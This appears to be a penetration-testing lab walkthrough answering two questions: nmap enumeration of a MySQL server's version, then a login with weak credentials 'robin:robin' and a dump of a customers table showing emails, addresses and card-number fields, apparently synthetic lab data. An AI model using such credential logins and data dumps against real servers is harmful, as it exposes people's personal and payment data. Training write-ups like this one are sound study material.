### `Enumerate the MySQL server and determine the version in use. (Format: MySQL X.X.XX)`

```shell
nmap -sC -sV -p3306 - 10.129.52.69 -v

PORT     STATE SERVICE VERSION
3306/tcp open  mysql   MySQL 8.0.27-0ubuntu0.20.04.1
| mysql-info: 
|   Protocol: 10
|   Version: 8.0.27-0ubuntu0.20.04.1
|   Thread ID: 402
|   Capabilities flags: 65535
|   Some Capabilities: SupportsCompression, Support41Auth, LongColumnFlag, IgnoreSpaceBeforeParenthesis, ODBCClient, Speaks41ProtocolOld, IgnoreSigpipes, FoundRows, SwitchToSSLAfterHandshake, ConnectWithDatabase, SupportsTransactions, InteractiveClient, SupportsLoadDataLocal, Speaks41ProtocolNew, DontAllowDatabaseTableColumn, LongPassword, SupportsMultipleResults, SupportsMultipleStatments, SupportsAuthPlugins
|   Status: Autocommit
|   Salt: 9\x0F\x190^33e[RHGpCy|n>R\x07
|_  Auth Plugin Name: caching_sha2_password

```

### `During our penetration test, we found weak credentials "robin:robin". We should try these against the MySQL server. What is the email address of the customer "Otto Lang"?`


```shell
mysql -u robin -probin -h 10.129.52.69
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MySQL connection id is 407
Server version: 8.0.27-0ubuntu0.20.04.1 (Ubuntu)

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MySQL [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| customers          |
| information_schema |
| mysql              |
| performance_schema |
| sys                |
+--------------------+
5 rows in set (0.027 sec)

MySQL [(none)]> use customer;
 ERROR 1049 (42000): Unknown database 'customer'
MySQL [(none)]> use customers;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
MySQL [customers]> show tables;
+---------------------+
| Tables_in_customers |
+---------------------+
| myTable             |
+---------------------+
1 row in set (0.003 sec)

MySQL [customers]> select * from myTable;
+----+---------------------+------------------------------------------+--------------------+-------------+-------------------------------+-----------------------------------+---------------------+------+
| id | name                | email                                    | country            | postalZip   | city                          | address                           | pan                 | cvv  |
+----+---------------------+------------------------------------------+--------------------+-------------+-------------------------------+-----------------------------------+---------------------+------+
|  1 | Emery Reyes         | diam.eu@icloud.htb                       | Spain              | 26-579      | Quảng Ngãi                    | 675-4432 Nunc Av.                 | 519358 94823463

...SNIP...
| 88 | Otto Lang           | ultrices@google.htb                      | France             | 76733-267   | Belfast                       | 4708 Auctor Rd.                   | 532222462818339
```